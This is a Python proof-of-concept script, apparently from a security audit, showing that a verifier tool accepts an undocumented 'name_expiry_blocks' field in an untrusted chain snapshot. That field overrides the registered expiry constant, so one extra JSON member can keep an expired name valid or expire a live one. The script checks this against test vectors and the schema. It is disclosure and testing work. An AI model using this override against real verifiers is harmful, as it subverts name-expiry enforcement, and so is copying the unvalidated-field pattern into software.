#!/usr/bin/env python3
"""PoC (LOW): an undocumented ChainView member overrides the registered LedgerBindingProfile consensus constant D.

SPEC-02 §1.2(2): every (network, genesis) MUST be bound to a registered LedgerBindingProfile "specifying its chain
consensus parameters: name_expiry_blocks (D) ...". SPEC-02 §2.2 lists every normative ChainView field (no
`name_expiry_blocks`) and states that verifier-owned limits are "never overridden by untrusted snapshot fields";
conformance/schemas/chainview.schema.json is closed and REJECTS the member.

Yet tools/seallink_verifier.py honours it:
    1352-1355  Tier1Verifier._name_expiry_blocks(): `if "name_expiry_blocks" in chain.raw: return int(...)`
    1213-1217  ChainView.name_expiry_blocks: same override, and 36000 for any unknown network
and the verifier never validates a ChainView against the published schema. One extra JSON member in the snapshot
therefore keeps an expired mainnet name live (or kills a live one). No vector uses the member, so nothing gates it.
Exit 0 == reproduced.
"""
from __future__ import annotations

import copy
import json
import sys
from pathlib import Path

sys.dont_write_bytecode = True
ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_security_suite as bss  # noqa: E402
import jsonschema  # noqa: E402
from referencing import Registry, Resource  # noqa: E402

cases = json.loads((ROOT / "vectors" / "security-conformance.json").read_text())["cases"]
base = next(c for c in cases if c["id"] == "bnd-name-history-exact-max-steps-admit")
chain = base["inputs"]["chain"]
last_h = chain["names"][base["inputs"]["name"]]["updates"][-1]["confirmed_height"]
print(f"vector {base['id']}: network={chain['network']} tip={chain['tip_height']} last name update at {last_h} (profile D = 36000)")


def run(mutate) -> tuple[str, str | None]:
    c = copy.deepcopy(base)
    mutate(c["inputs"]["chain"])
    return bss.execute_security_case(c)


def expire(ch: dict) -> None:
    ch["tip_height"] = last_h + 36000
    ch["best_header_height"] = ch["tip_height"]


def expire_with_knob(ch: dict) -> None:
    expire(ch)
    ch["name_expiry_blocks"] = 10 ** 9


def kill_live(ch: dict) -> None:
    ch["name_expiry_blocks"] = 1


r_base = run(lambda ch: None)
r_exp = run(expire)
r_knob = run(expire_with_knob)
r_kill = run(kill_live)
print(f"  baseline                                              -> {r_base}")
print(f"  tip = last_update + 36000 (expired on main)           -> {r_exp}")
print(f"  same, plus ChainView.name_expiry_blocks = 10**9       -> {r_knob}")
print(f"  live name, plus ChainView.name_expiry_blocks = 1      -> {r_kill}")

schema = json.loads((ROOT / "conformance" / "schemas" / "chainview.schema.json").read_text())
reg = Registry()
for p in list((ROOT / "schemas").glob("*.json")) + list((ROOT / "conformance" / "schemas").glob("*.json")):
    d = json.loads(p.read_text())
    reg = reg.with_resource(d.get("$id", p.name), Resource.from_contents(d))
validator = jsonschema.Draft202012Validator(schema, registry=reg)
knobbed = copy.deepcopy(chain)
knobbed["name_expiry_blocks"] = 10 ** 9
errs_base = [e.message for e in validator.iter_errors(chain)]
errs_knob = [e.message for e in validator.iter_errors(knobbed)]
print(f"  chainview.schema.json on the baseline view            -> {len(errs_base)} error(s)")
print(f"  chainview.schema.json on the knobbed view             -> {errs_knob[:1]}")
uses = sum(1 for c in cases if isinstance(c.get("inputs", {}).get("chain"), dict) and "name_expiry_blocks" in c["inputs"]["chain"])
print(f"  conformance vectors that set chain.name_expiry_blocks -> {uses}")

ok = (r_base == ("ADMIT", None) and r_exp == ("REFUSE", "NAME_EXPIRED") and r_knob == ("ADMIT", None)
      and r_kill == ("REFUSE", "NAME_EXPIRED") and not errs_base and errs_knob and uses == 0)
print()
if ok:
    print("[CONFIRMED] a schema-invalid, undocumented snapshot member overrides LedgerBindingProfile.name_expiry_blocks")
    sys.exit(0)
print("[NOT-REPRODUCED]")
sys.exit(1)
